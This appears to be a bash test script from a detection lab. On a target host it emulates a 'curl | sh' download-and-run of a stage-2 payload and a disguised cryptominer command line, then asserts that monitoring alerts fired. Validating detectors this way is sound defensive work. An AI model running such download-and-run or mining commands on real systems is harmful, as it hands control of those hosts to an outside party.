#!/usr/bin/env bash
# Scenario 06 — living-off-the-land fetch + offensive tooling on web1.
#   - download-and-run via a built-in tool  -> proc.lolbin
#   - a cryptominer command line             -> proc.attack_tool (critical)
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; source "$HERE/../lib.sh"
TGT="${TVX_TARGET:-web1}"; ASSERT_HOST="$TGT"; MON="$(seg_ip monitor)"
echo "[06] LOLBin fetch + miner  ->  proc.lolbin / proc.attack_tool  ($TGT)"
EX="$(snapshot_incidents)"

op_sudo "$TGT" '
  # curl | sh — classic stage-2 fetch. sleep FIRST so bash stays resident with
  # the "curl ... | sh" command line in its argv (if the pipeline ran last, bash
  # would exec-optimize into the final command and drop the cmdline).
  setsid bash -c "sleep 25; curl -s http://'"$MON"'/stage2 | sh" >/dev/null 2>&1 &
  # a miner command line (exec -a puts the stratum URL in argv)
  setsid bash -c '"'"'exec -a "xmrig --url stratum+tcp://pool.example:3333 -u wallet" sleep 25'"'"' >/dev/null 2>&1 &
' 2>/dev/null || true
echo "  on-host: ran 'curl | sh' and a stratum miner command line"

R=0
assert_fired "lolbin/curl-pipe-sh" proc.lolbin     "$EX" || R=1
assert_fired "tool/cryptominer"    proc.attack_tool "$EX" || R=1
lab_release "$TGT"
op_sudo "$TGT" 'pkill -f stage2; pkill -f stratum' 2>/dev/null || true
exit $R
